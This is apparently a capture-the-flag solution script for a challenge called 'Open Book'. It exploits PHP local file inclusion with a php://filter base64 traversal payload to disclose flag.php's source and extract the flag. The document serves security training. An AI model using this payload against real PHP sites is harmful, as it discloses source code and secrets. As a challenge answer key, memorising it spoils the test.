#!/usr/bin/env python3
"""Solution for web-open-book ("Open Book").

The router does `include $page . '.php'`, so a traversal straight to the
deploy-time secret (`?page=../flag`) *executes* flag.php: it returns 403
"Access denied." and never shows its source.

The `.php` suffix is also what kills every ordinary file-read route: the
suffix is glued on after the wrapper's `resource=` part, which is exactly
where we want it.

    ?page=php://filter/convert.base64-encode/resource=../flag
        -> php://filter/convert.base64-encode/resource=../flag.php

php://filter reads the file as bytes and hands the *transformed* stream to
the compiler. base64 output is not PHP code, so it is emitted verbatim as
inline HTML instead of being executed -> full source disclosure.

Usage:  python3 solve.py [--url http://127.0.0.1:8080]
"""
import argparse
import base64
import re
import sys
import urllib.parse
import urllib.error
import urllib.request

PAYLOAD = "php://filter/convert.base64-encode/resource=../flag"


def get(url: str, page: str) -> str:
    target = url.rstrip("/") + "/?page=" + urllib.parse.quote(page, safe="")
    req = urllib.request.Request(target, headers={"User-Agent": "open-book-solver"})
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as err:  # the executed page answers 403 on purpose
        return err.read().decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8080")
    args = ap.parse_args()

    # 1. Sanity check: the honest read really does execute the page.
    probe = get(args.url, "../flag")
    print(f"[*] ?page=../flag -> {probe.strip()!r}")
    if "rectf26{" in probe:
        print("[!] flag leaked without the filter wrapper - challenge is broken")
        return 2

    # 2. Read it as data instead of as code.
    body = get(args.url, PAYLOAD)
    blob = re.search(r"[A-Za-z0-9+/=]{60,}", body)
    if not blob:
        print(f"[!] no base64 in response: {body[:300]!r}")
        return 1

    source = base64.b64decode(blob.group(0) + "==" * 3).decode("utf-8", "replace")
    print("[*] disclosed source of /var/www/flag.php:")
    print("-" * 62)
    print(source.rstrip())
    print("-" * 62)

    flag = re.search(r"rectf26\{[^}]+\}", source)
    if not flag:
        print("[!] no flag in the disclosed source")
        return 1
    print(flag.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
